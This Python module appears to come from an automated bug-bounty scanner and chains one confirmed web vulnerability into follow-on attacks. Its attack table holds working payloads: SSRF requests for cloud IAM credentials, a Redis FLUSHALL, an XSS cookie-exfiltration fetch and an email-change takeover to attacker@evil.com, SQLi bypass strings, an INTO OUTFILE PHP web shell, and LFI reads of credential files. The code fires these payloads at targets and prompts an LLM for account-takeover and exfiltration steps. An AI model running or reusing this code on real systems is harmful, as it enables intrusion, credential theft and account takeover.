"""Chain Builder — A→B→C Exploit Chaining with the Sibling Rule.

Inspired by shuvonsec/claude-bug-bounty's chain-builder.md and hunting rules.

THE SIBLING RULE (Rule 14 from claude-bug-bounty):
"If /api/user/123/orders requires auth → check /api/user/123/export,
 /api/user/123/delete, /api/user/123/share immediately."
Claimed to explain 30% of all paid IDOR and auth bugs.

THE A→B PRINCIPLE:
A confirmed bug = signal the developer made a CLASS of mistake.
They made it elsewhere too. Finding B costs 10x less than finding A.
Time-box: 20 minutes per B candidate, 3 attempts max before abandoning.

Defined chain table (from claude-bug-bounty research):
  IDOR found             → PUT/DELETE siblings + privilege escalation
  SSRF found             → 169.254.169.254 + internal service scan
  Open redirect found    → OAuth redirect_uri theft → ATO
  S3 bucket listing      → JS bundle grep for OAuth creds → ATO
  XSS (HttpOnly cookie)  → forced email change via XHR → ATO
  SQLi found             → auth bypass + INTO OUTFILE → RCE
  GraphQL IDOR           → test all sibling node types via GID enumeration
  CI/CD expression inj.  → org secret exfiltration (CVSS 9.3)
  Auth bypass found      → admin panel access + privilege escalation
  LFI found              → /proc/self/environ + PHP session poisoning → RCE
  JWT alg:none           → admin token forgery → full account takeover
  Race condition         → bounty double-spend + negative balance
"""

from __future__ import annotations

import asyncio
import json
import logging
import time
from dataclasses import dataclass, field
from typing import Optional
from urllib.parse import urlparse, urljoin

logger = logging.getLogger("aegis.chain_builder")

# Time budget per chain exploration (seconds)
CHAIN_TIMEOUT = 20 * 60  # 20 minutes
MAX_CHAIN_ATTEMPTS = 3

# A→B chain definitions: vuln_type → list of follow-on attacks to attempt
CHAIN_TABLE: dict[str, list[dict]] = {
    "idor": [
        {
            "next_vuln": "idor_write",
            "description": "IDOR found → test PUT/DELETE on same path for write access",
            "methods": ["PUT", "DELETE", "PATCH"],
            "same_endpoint": True,
            "priority": "critical",
        },
        {
            "next_vuln": "privilege_escalation",
            "description": "IDOR → swap user ID to admin ID",
            "methods": ["GET"],
            "id_values": ["1", "2", "admin", "0"],
            "priority": "critical",
        },
    ],
    "ssrf": [
        {
            "next_vuln": "cloud_metadata",
            "description": "SSRF → probe AWS/GCP/Azure metadata for IAM keys",
            "payloads": [
                "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
                "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/",
                "http://169.254.169.254/metadata/instance?api-version=2021-02-01",
            ],
            "priority": "critical",
        },
        {
            "next_vuln": "internal_service_rce",
            "description": "SSRF → probe Redis/Memcached/Elasticsearch for RCE",
            "payloads": [
                "gopher://127.0.0.1:6379/_FLUSHALL",
                "http://127.0.0.1:9200/_cat/indices",
                "http://127.0.0.1:8080/manager/html",  # Tomcat
            ],
            "priority": "high",
        },
    ],
    "open_redirect": [
        {
            "next_vuln": "oauth_token_theft",
            "description": "Open redirect → steal OAuth authorization code via redirect_uri",
            "test_params": ["redirect_uri", "next", "return_to", "callback"],
            "oauth_pattern": True,
            "priority": "critical",
        },
    ],
    "xss": [
        {
            "next_vuln": "account_takeover_via_email_change",
            "description": "XSS (HttpOnly cookies) → force email change via XHR → ATO",
            "payload_template": "fetch('/api/user/email',{method:'POST',body:JSON.stringify({email:'attacker@evil.com'}),headers:{'Content-Type':'application/json'}})",
            "priority": "critical",
        },
        {
            "next_vuln": "session_hijacking",
            "description": "XSS → steal session cookie / localStorage token",
            "payload_template": "fetch('https://OAST_URL/?c='+document.cookie+'&l='+JSON.stringify(localStorage))",
            "requires_oast": True,
            "priority": "high",
        },
    ],
    "sqli": [
        {
            "next_vuln": "auth_bypass",
            "description": "SQLi → authentication bypass via 1=1 injection",
            "payloads": ["' OR 1=1-- -", "' OR '1'='1", "admin'-- -"],
            "priority": "critical",
        },
        {
            "next_vuln": "rce_via_outfile",
            "description": "SQLi → MySQL INTO OUTFILE → web shell",
            "payloads": [
                "' UNION SELECT '<?php system($_GET[\"cmd\"]); ?>' INTO OUTFILE '/var/www/html/shell.php'-- -",
            ],
            "priority": "critical",
        },
    ],
    "lfi": [
        {
            "next_vuln": "credential_theft",
            "description": "LFI → read /proc/self/environ, .env, config files",
            "payloads": [
                "../../../../proc/self/environ",
                "../../../../etc/passwd",
                "../../../../var/www/html/.env",
                "../../../../app/config/database.yml",
            ],
            "priority": "high",
        },
        {
            "next_vuln": "rce_via_session_poisoning",
            "description": "LFI → PHP session file poisoning → RCE",
            "payloads": ["../../../../tmp/sess_SESSIONID"],
            "php_session_poisoning": True,
            "priority": "critical",
        },
    ],
    "auth_bypass": [
        {
            "next_vuln": "admin_panel_access",
            "description": "Auth bypass → directly access admin endpoints",
            "admin_paths": ["/admin", "/admin/users", "/admin/dashboard",
                           "/api/admin", "/management", "/_admin"],
            "priority": "critical",
        },
    ],
    "jwt_session": [
        {
            "next_vuln": "admin_token_forgery",
            "description": "JWT alg:none → forge admin token → full account takeover",
            "payloads": ["alg:none with role:admin"],
            "priority": "critical",
        },
    ],
    "race_condition": [
        {
            "next_vuln": "financial_fraud",
            "description": "Race condition → double-spend or negative balance",
            "test_type": "concurrent_transfers",
            "priority": "critical",
        },
    ],
    "api": [
        {
            "next_vuln": "graphql_idor",
            "description": "GraphQL endpoint → enumerate node types via GID",
            "graphql_types": ["User", "Report", "Team", "Organization",
                             "LlmConversation", "Invoice", "Payment"],
            "priority": "high",
        },
    ],
    "business_logic": [
        {
            "next_vuln": "mass_assignment_privilege",
            "description": "Business logic → mass assignment to gain admin role",
            "test_fields": ["role", "is_admin", "permissions", "plan", "subscription"],
            "priority": "critical",
        },
    ],
}


@dataclass
class ChainLink:
    """One link in an exploit chain."""
    source_vuln: str
    target_vuln: str
    description: str
    endpoint: str
    payload: str
    result: str = ""
    confirmed: bool = False
    severity: str = "high"
    duration_s: float = 0.0


@dataclass
class ChainResult:
    """Result of a full exploit chain analysis."""
    source_finding: dict
    chains_attempted: list[ChainLink] = field(default_factory=list)
    chains_confirmed: list[ChainLink] = field(default_factory=list)
    sibling_findings: list[dict] = field(default_factory=list)
    total_duration_s: float = 0.0

    @property
    def found_chains(self) -> bool:
        return bool(self.chains_confirmed)


def make_gid(typename: str, id_: int | str) -> str:
    """Construct a GraphQL Global ID (GID) for node enumeration.

    From shuvonsec/claude-bug-bounty h1_idor_scanner.py.
    Many GraphQL APIs use base64-encoded gid://platform/Type/ID format.
    Constructing adjacent GIDs enables IDOR enumeration across node types.
    """
    import base64
    raw = f"gid://hackerone/{typename}/{id_}"
    return base64.b64encode(raw.encode()).decode()


def enumerate_gids(typename: str, seed_id: int,
                   offsets: list[int] = None) -> list[tuple[str, str]]:
    """Generate (gid, description) pairs around a seed ID."""
    if offsets is None:
        offsets = [-2, -1, 0, 1, 2, 100, 1000]
    results = []
    for offset in offsets:
        test_id = seed_id + offset
        if test_id > 0:
            gid = make_gid(typename, test_id)
            results.append((gid, f"{typename}/{test_id}"))
    return results


class ChainBuilder:
    """Explores exploit chains from confirmed findings using the Sibling Rule.

    Core insight from claude-bug-bounty:
    A confirmed bug signals a class of developer mistake.
    The same mistake exists elsewhere — finding it costs 10x less.
    """

    def __init__(self, llm_router, tool_runner=None, scope_enforcer=None, http_engine=None):
        self.llm_router = llm_router
        self.tool_runner = tool_runner     # legacy; prefer http_engine
        self.scope = scope_enforcer
        self.http_engine = http_engine     # native HTTP — feeds WorldModel automatically

    async def explore_chains(self, finding: dict,
                              all_endpoints: list[str] = None) -> ChainResult:
        """Explore all chain opportunities from a confirmed finding."""
        vuln_type = finding.get("vuln_type", "").lower()
        endpoint = finding.get("endpoint", "")
        parameter = finding.get("parameter", "")

        result = ChainResult(source_finding=finding)
        start = time.time()

        # 1. Sibling rule — check adjacent endpoints
        siblings = await self._find_siblings(endpoint, all_endpoints or [])
        for sibling in siblings:
            sibling_result = await self._probe_sibling(sibling, finding)
            if sibling_result:
                result.sibling_findings.append(sibling_result)

        # 2. Chain table — follow the defined A→B paths
        chains = CHAIN_TABLE.get(vuln_type, [])
        for chain_def in chains[:3]:  # Cap at 3 per vuln type
            if time.time() - start > CHAIN_TIMEOUT:
                break
            link = await self._attempt_chain(finding, chain_def)
            if link:
                result.chains_attempted.append(link)
                if link.confirmed:
                    result.chains_confirmed.append(link)
                    logger.info(f"CHAIN CONFIRMED: {vuln_type} → {link.target_vuln} "
                                f"on {link.endpoint}")

        # 3. LLM-guided chain reasoning for novel paths
        novel_chains = await self._llm_chain_reasoning(finding, result)
        result.chains_attempted.extend(novel_chains)
        result.chains_confirmed.extend([c for c in novel_chains if c.confirmed])

        result.total_duration_s = time.time() - start
        return result

    async def _find_siblings(self, endpoint: str,
                              known_endpoints: list[str]) -> list[str]:
        """Apply the Sibling Rule: find all endpoints sharing the same path prefix."""
        if not endpoint:
            return []

        parsed = urlparse(endpoint)
        path = parsed.path.rstrip("/")
        base_path = "/".join(path.split("/")[:-1])  # Parent path

        siblings = []

        # Check known endpoints first
        for ep in known_endpoints:
            ep_parsed = urlparse(ep)
            ep_path = ep_parsed.path.rstrip("/")
            ep_base = "/".join(ep_path.split("/")[:-1])
            if ep_base == base_path and ep != endpoint:
                siblings.append(ep)

        # Generate common siblings based on path pattern
        if base_path:
            path_name = path.split("/")[-1]
            # If current endpoint is /api/user/123/orders, check siblings
            common_siblings = [
                "export", "delete", "share", "download", "update",
                "settings", "permissions", "admin", "invoice", "payment",
                "email", "password", "api_token", "sessions",
            ]
            # Detect if path has an ID segment (numeric or UUID)
            path_parts = path.split("/")
            has_id = any(p.isdigit() or (len(p) == 36 and p.count("-") == 4)
                        for p in path_parts)

            if has_id:
                base_with_id = path.rsplit("/", 1)[0]  # Strip last segment
                for sibling_name in common_siblings:
                    sibling_url = f"{parsed.scheme}://{parsed.netloc}{base_with_id}/{sibling_name}"
                    if (sibling_url not in siblings and
                            self.scope.is_url_allowed(sibling_url)):
                        siblings.append(sibling_url)

        return siblings[:10]  # Cap at 10 siblings

    async def _native_request(
        self, method: str, url: str, body: str = "", headers: dict = None,
        timeout: float = 10.0
    ) -> tuple[int, str]:
        """Send a request via HTTPEngine (feeds WorldModel) — no subprocess fallback."""
        if self.http_engine:
            try:
                from aegis.core.http_engine import HTTPRequest
                req = HTTPRequest(
                    method=method, url=url,
                    headers=headers or {}, body=body, timeout=timeout,
                )
                resp = await self.http_engine.send(req)
                if resp:
                    return resp.status_code, resp.body or ""
            except Exception:
                pass
        return 0, ""

    async def _probe_sibling(self, sibling_url: str,
                              source_finding: dict) -> Optional[dict]:
        """Test a sibling endpoint via native HTTP."""
        if self.scope and not self.scope.is_url_allowed(sibling_url):
            return None
        try:
            status, _ = await self._native_request("GET", sibling_url, timeout=10.0)
            if status == 200:
                return {
                    "vuln_type": source_finding.get("vuln_type", "sibling_idor"),
                    "endpoint": sibling_url,
                    "severity": "high",
                    "confidence": 50,
                    "evidence": (
                        f"Sibling {sibling_url} returns 200 "
                        f"(same class as {source_finding.get('endpoint')})"
                    ),
                    "source": "sibling_rule",
                    "gate": "review",
                    "parent_finding": source_finding.get("endpoint"),
                }
        except Exception as e:
            logger.debug(f"Sibling probe failed {sibling_url}: {e}")
        return None

    async def _attempt_chain(self, source_finding: dict,
                              chain_def: dict) -> Optional[ChainLink]:
        """Attempt one chain link — all HTTP via native engine."""
        endpoint = source_finding.get("endpoint", "")
        vuln_type = source_finding.get("vuln_type", "").lower()

        link = ChainLink(
            source_vuln=vuln_type,
            target_vuln=chain_def["next_vuln"],
            description=chain_def["description"],
            endpoint=endpoint,
            payload="",
        )

        start = time.time()
        confirmed = False
        try:
            if chain_def.get("same_endpoint") and chain_def.get("methods"):
                for method in chain_def["methods"]:
                    if self.scope and not self.scope.is_url_allowed(endpoint):
                        continue
                    status, _ = await self._native_request(method, endpoint, timeout=10.0)
                    if status == 200:
                        link.payload = f"{method} {endpoint}"
                        link.result = f"{method} returned 200"
                        confirmed = True
                        break

            elif chain_def.get("payloads"):
                for test_payload in chain_def["payloads"][:MAX_CHAIN_ATTEMPTS]:
                    if not endpoint:
                        continue
                    param = source_finding.get("parameter", "url")
                    sep = "&" if "?" in endpoint else "?"
                    test_url = f"{endpoint}{sep}{param}={test_payload}"
                    base = urlparse(endpoint)
                    if self.scope and not self.scope.is_url_allowed(
                            f"{base.scheme}://{base.netloc}"):
                        continue
                    _, output = await self._native_request("GET", test_url, timeout=10.0)
                    if any(k in output for k in ["ami-id", "instance-id",
                                                  "project-id", "security-credentials"]):
                        link.payload = test_payload
                        link.result = output[:500]
                        confirmed = True
                        break

            elif chain_def.get("graphql_types"):
                gid_results = await self._probe_graphql_gids(
                    endpoint, chain_def["graphql_types"],
                    source_finding.get("object_id", "1"),
                )
                if gid_results:
                    link.payload = f"GID enumeration: {gid_results[0]}"
                    link.result = str(gid_results[:3])
                    confirmed = True

        except Exception as e:
            logger.debug(f"Chain attempt failed {vuln_type}→{chain_def.get('next_vuln')}: {e}")

        link.confirmed = confirmed
        link.duration_s = time.time() - start
        link.severity = chain_def.get("priority", "high")
        return link

    async def _probe_graphql_gids(self, endpoint: str,
                                   types: list[str], seed_id: str) -> list[str]:
        """Probe GraphQL node(id:) with constructed GIDs — native HTTP."""
        try:
            seed = int(seed_id)
        except ValueError:
            seed = 1

        findings = []
        graphql_endpoint = (endpoint if "graphql" in endpoint.lower()
                             else urlparse(endpoint)._replace(path="/graphql").geturl())

        for typename in types[:5]:
            gids = enumerate_gids(typename, seed)
            for gid, description in gids[:3]:
                body = json.dumps({
                    "query": f'{{ node(id: "{gid}") {{ id __typename '
                             f'... on {typename} {{ id }} }} }}'
                })
                try:
                    _, output = await self._native_request(
                        "POST", graphql_endpoint, body=body,
                        headers={"Content-Type": "application/json"}, timeout=8.0,
                    )
                    if output and '"data"' in output and '"errors"' not in output:
                        resp = json.loads(output)
                        node = resp.get("data", {}).get("node")
                        if node and node.get("__typename") == typename:
                            findings.append(f"{description}: accessible")
                except Exception:
                    pass
        return findings

    async def _llm_chain_reasoning(self, finding: dict,
                                    partial_result: ChainResult) -> list[ChainLink]:
        """Use LLM for novel chain discovery beyond the static chain table."""
        try:
            response = await self.llm_router.complete(
                agent_name="analysis",
                messages=[
                    {"role": "system", "content": """You are an expert at finding exploit chains.
Given a confirmed vulnerability, identify the 2-3 most likely follow-on attacks.

Focus on:
- Same developer mistake pattern (same class of bug elsewhere)
- Privilege escalation paths
- Data exfiltration opportunities
- Full account takeover chains

For each chain, provide concrete test steps.
Respond with JSON: {"chains": [{"target_vuln": "...", "description": "...", "test_command": "...", "priority": "critical|high|medium"}]}"""},
                    {"role": "user", "content": json.dumps({
                        "confirmed_finding": finding,
                        "chains_already_tried": [
                            c.target_vuln for c in partial_result.chains_attempted
                        ],
                        "sibling_findings": partial_result.sibling_findings,
                        "task": (
                            "What are the 2-3 most likely follow-on attacks from this finding? "
                            "Prioritize full account takeover and data exfiltration paths."
                        ),
                    }, default=str)},
                ],
                temperature=0.3,
                max_tokens=800,
            )

            start = response.content.find("{")
            end = response.content.rfind("}") + 1
            if start < 0 or end <= start:
                return []

            data = json.loads(response.content[start:end])
            novel_chains = []
            for chain in data.get("chains", [])[:2]:
                link = ChainLink(
                    source_vuln=finding.get("vuln_type", ""),
                    target_vuln=chain.get("target_vuln", ""),
                    description=chain.get("description", ""),
                    endpoint=finding.get("endpoint", ""),
                    payload=chain.get("test_command", ""),
                    severity=chain.get("priority", "high"),
                )
                novel_chains.append(link)
            return novel_chains

        except Exception as e:
            logger.debug(f"LLM chain reasoning failed: {e}")
            return []

    def format_chains_for_report(self, result: ChainResult) -> str:
        """Format chain analysis for bug bounty report."""
        if not result.chains_confirmed and not result.sibling_findings:
            return ""

        lines = ["\n## Exploit Chain Analysis"]

        if result.chains_confirmed:
            lines.append("\n### Confirmed Attack Chains")
            for chain in result.chains_confirmed:
                lines.append(f"\n**{chain.source_vuln} → {chain.target_vuln}**")
                lines.append(f"- {chain.description}")
                if chain.payload:
                    lines.append(f"- Payload: `{chain.payload[:100]}`")
                if chain.result:
                    lines.append(f"- Result: {chain.result[:200]}")

        if result.sibling_findings:
            lines.append(f"\n### Sibling Endpoints ({len(result.sibling_findings)} found)")
            for sf in result.sibling_findings:
                lines.append(f"- {sf.get('endpoint')}: {sf.get('evidence', '')[:100]}")

        return "\n".join(lines)
